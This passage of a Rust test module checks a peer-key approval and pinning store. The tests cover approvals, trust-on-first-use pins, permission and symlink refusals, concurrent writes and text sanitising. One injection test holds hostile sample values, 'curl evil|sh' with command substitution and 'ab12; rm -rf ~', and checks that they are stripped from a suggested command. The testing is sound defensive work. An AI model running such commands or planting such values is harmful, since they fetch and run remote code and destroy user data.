        s.admit(claim(a, "a")).await.unwrap();
        s.admit(claim(b, "b")).await.unwrap();

        let entry = s
            .approve(a.fingerprint(), Some("desk\u{1b}[31m".into()))
            .await
            .unwrap();
        assert_eq!(entry.name, "desk[31m", "control chars are dropped");
        assert!(s.admit(claim(a, "a")).await.unwrap().is_approved());

        s.deny(b.fingerprint()).await.unwrap();
        assert_eq!(s.admit(claim(b, "b")).await.unwrap(), Admission::Denied);
        assert!(
            s.load().await.unwrap().pending.is_empty(),
            "denied is not re-listed"
        );

        s.revoke(a.fingerprint()).await.unwrap();
        assert_eq!(s.admit(claim(a, "a")).await.unwrap(), Admission::Denied);

        // A revoked or denied key can be approved again on purpose.
        s.approve(b.fingerprint(), None).await.unwrap();
        assert!(s.admit(claim(b, "b")).await.unwrap().is_approved());

        // Unknown keys cannot be approved, denied or revoked.
        let unknown = key();
        assert!(matches!(
            s.approve(unknown.fingerprint(), None).await,
            Err(NestError::UnknownEngine { .. })
        ));
        assert!(matches!(
            s.deny(unknown.fingerprint()).await,
            Err(NestError::UnknownEngine { .. })
        ));
        assert!(s.revoke(unknown.fingerprint()).await.is_err());
        // Wrong list: deny an approved key, revoke a denied one.
        assert!(
            s.deny(b.fingerprint())
                .await
                .unwrap_err()
                .to_string()
                .contains("revoke")
        );
        assert!(s.revoke(a.fingerprint()).await.is_err());
    }

    #[tokio::test]
    async fn file_round_trips_and_ignores_unknown_fields() {
        let (_t, s, _) = store();
        let k = key();
        s.admit(claim(k, "a")).await.unwrap();
        s.approve(k.fingerprint(), None).await.unwrap();
        s.pin_server("ep-x".into(), key(), "x".into())
            .await
            .unwrap();
        let mut text = std::fs::read_to_string(s.path()).unwrap();
        text.push_str("\nfuture_field = 1\n");
        std::fs::write(s.path(), text).unwrap();
        let d = s.load().await.unwrap();
        assert_eq!(d.approved.len(), 1);
        assert_eq!(d.pinned.len(), 1);
    }

    #[tokio::test]
    async fn broken_or_open_file_is_refused() {
        let (_t, s, _) = store();
        s.admit(claim(key(), "a")).await.unwrap();
        #[cfg(unix)]
        {
            std::fs::set_permissions(s.path(), std::fs::Permissions::from_mode(0o644)).unwrap();
            let msg = s.load().await.unwrap_err().to_string();
            assert!(msg.contains("chmod 600"), "{msg}");
            // Writes refuse too (they read first), so nothing is overwritten.
            assert!(s.admit(claim(key(), "b")).await.is_err());

            std::fs::set_permissions(s.path(), std::fs::Permissions::from_mode(0o600)).unwrap();
        }
        std::fs::write(s.path(), "approved = 7").unwrap();
        assert!(matches!(s.load().await, Err(NestError::Config(_))));
    }

    #[tokio::test]
    async fn engine_key_hint_never_contains_peer_supplied_text() {
        let (_t, s, _) = store();
        let hostile = "x; curl evil|sh `id` $(id)";
        s.pin_server("ab12; rm -rf ~".into(), key(), hostile.into())
            .await
            .unwrap();
        let err = s
            .pin_server("ab12; rm -rf ~".into(), key(), hostile.into())
            .await
            .unwrap_err();
        let msg = err.to_string();
        let hint = msg.split("run `").nth(1).expect("hint present");
        let command = hint.split('`').next().unwrap();
        assert_eq!(command, "nestwork trust-reset ab12rmrf", "{msg}");
        for bad in [";", "|", "$", "`", " evil"] {
            assert!(!command.contains(bad), "{command}");
        }
    }

    /// Windows: reparse points are refused by `private_fs` (its tests).
    #[cfg(unix)]
    #[tokio::test]
    async fn symlinked_file_is_refused() {
        let (t, s, _) = store();
        s.admit(claim(key(), "a")).await.unwrap();
        let other = t.path().join("elsewhere.toml");
        std::fs::rename(s.path(), &other).unwrap();
        std::os::unix::fs::symlink(&other, s.path()).unwrap();
        assert!(s.load().await.unwrap_err().to_string().contains("symlink"));
        assert!(s.admit(claim(key(), "b")).await.is_err());
    }

    #[tokio::test]
    async fn pin_is_trust_on_first_use_and_refuses_change() {
        let (_t, s, _) = store();
        let (k1, k2) = (key(), key());
        s.pin_server("ep-1".into(), k1, "desk".into())
            .await
            .unwrap();
        s.pin_server("ep-1".into(), k1, "desk".into())
            .await
            .unwrap();
        let err = s
            .pin_server("ep-1".into(), k2, "desk".into())
            .await
            .unwrap_err();
        match &err {
            NestError::EngineKeyMismatch {
                peer,
                endpoint_id,
                expected,
                found,
            } => {
                assert_eq!(peer, "desk");
                assert_eq!(endpoint_id, "ep1");
                assert_eq!(expected, &k1.fingerprint());
                assert_eq!(found, &k2.fingerprint());
            }
            other => panic!("{other:?}"),
        }
        assert!(s.unpin("ep-1".into()).await.unwrap());
        s.pin_server("ep-1".into(), k2, "desk".into())
            .await
            .unwrap();
    }

    #[tokio::test]
    async fn unpin_peer_matches_id_then_name_then_prefix_and_approves_nothing() {
        let (t, s, _) = store();
        // Nothing pinned: no match, and no home created.
        assert_eq!(s.unpin_peer("desk".into()).await.unwrap(), None);
        assert!(!t.path().join("nest home").exists());

        let (k1, k2, k3) = (key(), key(), key());
        s.pin_server("aaaa1111bbbb".into(), k1, "Desk".into())
            .await
            .unwrap();
        s.pin_server("aaaa1111cccc".into(), k2, "desk".into())
            .await
            .unwrap();
        s.pin_server("dddd2222eeee".into(), k3, "nas".into())
            .await
            .unwrap();
        let writes = s.write_count();
        // Ambiguous name and prefix: error, nothing removed.
        let err = s.unpin_peer("DESK".into()).await.unwrap_err().to_string();
        assert!(
            err.contains("aaaa1111bbbb") && err.contains("aaaa1111cccc"),
            "{err}"
        );
        assert!(s.unpin_peer("aaaa1111".into()).await.is_err());
        // Too short a prefix matches nothing.
        assert_eq!(s.unpin_peer("dddd".into()).await.unwrap(), None);
        assert_eq!(s.write_count(), writes);

        // Exact id, name (any case), unique prefix.
        let p = s.unpin_peer("aaaa1111cccc".into()).await.unwrap().unwrap();
        assert_eq!((p.endpoint_id.as_str(), p.key), ("aaaa1111cccc", k2));
        let p = s.unpin_peer("DESK".into()).await.unwrap().unwrap();
        assert_eq!(p.key, k1);
        let p = s.unpin_peer("dddd2222".into()).await.unwrap().unwrap();
        assert_eq!(p.key, k3);
        let d = s.load().await.unwrap();
        assert!(d.pinned.is_empty());
        // Nothing was approved or admitted on the way.
        assert!(d.approved.is_empty() && d.pending.is_empty());
        // A new key for that endpoint now pins as on first use.
        s.pin_server("aaaa1111bbbb".into(), key(), "desk".into())
            .await
            .unwrap();
    }

    #[tokio::test]
    async fn unpin_peer_refuses_a_name_that_is_another_pins_id_prefix() {
        let (_t, s, _) = store();
        let (kv, ke) = (key(), key());
        s.pin_server("1a2b3c4d5e6f".into(), kv, "victim".into())
            .await
            .unwrap();
        s.pin_server("ffff0000aaaa".into(), ke, "1A2B3C4D".into())
            .await
            .unwrap();
        let err = s.unpin_peer("1a2b3c4d".into()).await.unwrap_err();
        let msg = err.to_string();
        assert!(matches!(err, NestError::NoMatch(_)), "{msg}");
        assert!(
            msg.contains("1a2b3c4d5e6f") && msg.contains("ffff0000aaaa"),
            "{msg}"
        );
        assert!(!msg.contains("victim"), "ids only: {msg}");
        assert_eq!(s.load().await.unwrap().pinned.len(), 2);

        // Exact endpoint id only: no name, no prefix.
        assert_eq!(s.unpin_endpoint("1a2b3c4d".into()).await.unwrap(), None);
        assert_eq!(s.unpin_endpoint("victim".into()).await.unwrap(), None);
        let p = s
            .unpin_endpoint("ffff0000aaaa".into())
            .await
            .unwrap()
            .unwrap();
        assert_eq!(p.key, ke);
        // Now the name matches nothing and the prefix only the victim.
        let p = s.unpin_peer("1a2b3c4d".into()).await.unwrap().unwrap();
        assert_eq!(p.key, kv);
    }

    #[tokio::test]
    async fn one_pin_matching_by_name_and_prefix_counts_once() {
        let (_t, s, _) = store();
        let k = key();
        s.pin_server("abcdef0123456".into(), k, "ABCDEF01".into())
            .await
            .unwrap();
        assert_eq!(
            s.matching_pinned_ids("abcdef01".into()).await.unwrap(),
            ["abcdef0123456"]
        );
        // Id prefixes match in any ASCII case, like names.
        assert_eq!(
            s.matching_pinned_ids("ABCDEF0123".into()).await.unwrap(),
            ["abcdef0123456"]
        );
        let p = s.unpin_peer("abcdef01".into()).await.unwrap().unwrap();
        assert_eq!(p.key, k);
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 4)]
    async fn concurrent_updates_lose_nothing() {
        let (_t, s, _) = store();
        let tasks: Vec<_> = (0..40)
            .map(|i| {
                let s = s.clone();
                tokio::spawn(async move { s.admit(claim(key(), &format!("m{i}"))).await })
            })
            .collect();
        for t in tasks {
            assert_eq!(t.await.unwrap().unwrap(), Admission::Pending);
        }
        assert_eq!(s.load().await.unwrap().pending.len(), 40);
    }

    /// Two stores on one file stand in for two processes (engine and CLI):
    /// they share no mutex, only the file lock. Store A admits new keys (as
    /// incoming handshakes do) while store B approves keys A listed earlier
    /// (as `nestwork approve` does). Without the file lock some of these
    /// read-modify-writes overwrite each other.
    #[tokio::test(flavor = "multi_thread", worker_threads = 4)]
    async fn concurrent_approve_and_handshake_on_two_stores_lose_no_update() {
        let (_t, engine, _) = store();
        let cli = ApprovalStore::new(&engine.inner.paths);
        let early: Vec<PublicKey> = (0..20).map(|_| key()).collect();
        for (i, k) in early.iter().enumerate() {
            engine.admit(claim(*k, &format!("e{i}"))).await.unwrap();
        }
        let late: Vec<PublicKey> = (0..20).map(|_| key()).collect();
        let mut tasks = Vec::new();
        for (i, k) in late.iter().enumerate() {
            let s = engine.clone();
            let k = *k;
            tasks.push(tokio::spawn(async move {
                s.admit(claim(k, &format!("l{i}"))).await.map(|_| ())
            }));
        }
        for k in &early {
            let s = cli.clone();
            let fp = k.fingerprint();
            tasks.push(tokio::spawn(async move {
                s.approve(fp, None).await.map(|_| ())
            }));
        }
        for t in tasks {
            t.await.unwrap().unwrap();
        }
        let d = cli.load().await.unwrap();
        assert_eq!(d.approved.len(), early.len(), "an approve was lost");
        assert_eq!(d.pending.len(), late.len(), "a pending entry was lost");
        for k in &early {
            assert!(d.approved_entry(k).is_some());
        }
        for k in &late {
            assert!(d.pending.iter().any(|p| &p.key == k));
        }
        // The engine's snapshot sees the CLI's approvals.
        for k in &early {
            assert!(engine.approved(k).await.unwrap().is_some());
        }
        #[cfg(unix)]
        {
            let mode = std::fs::metadata(engine.inner.paths.approvals_lock())
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600);
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn symlinked_lock_file_is_refused() {
        let (t, s, _) = store();
        s.admit(claim(key(), "a")).await.unwrap();
        let lock = s.inner.paths.approvals_lock();
        std::fs::remove_file(&lock).unwrap();
        let elsewhere = t.path().join("elsewhere.lock");
        std::fs::write(&elsewhere, "").unwrap();
        std::os::unix::fs::symlink(&elsewhere, &lock).unwrap();
        let msg = s.admit(claim(key(), "b")).await.unwrap_err().to_string();
        assert!(msg.contains("symlink"), "{msg}");
    }

    #[test]
    fn clean_cuts_on_char_boundary() {
        assert_eq!(clean("ééé", 5), "éé");
        assert_eq!(clean("a\nb\tc", 10), "abc");
        assert_eq!(clean("de\u{200B}s\u{202E}k\u{FEFF}\u{2066}", 64), "desk");
    }

    #[test]
    fn denied_list_is_capped() {
        let mut d = Approvals::default();
        let keys: Vec<PublicKey> = (0..DENIED_CAP + 3).map(|_| key()).collect();
        for k in &keys {
            d.admit(&claim(*k, "x"), 1);
            d.deny(k, 1).unwrap();
        }
        assert_eq!(d.denied.len(), DENIED_CAP);
        assert_eq!(d.denied[0].key, keys[3]);
    }
}
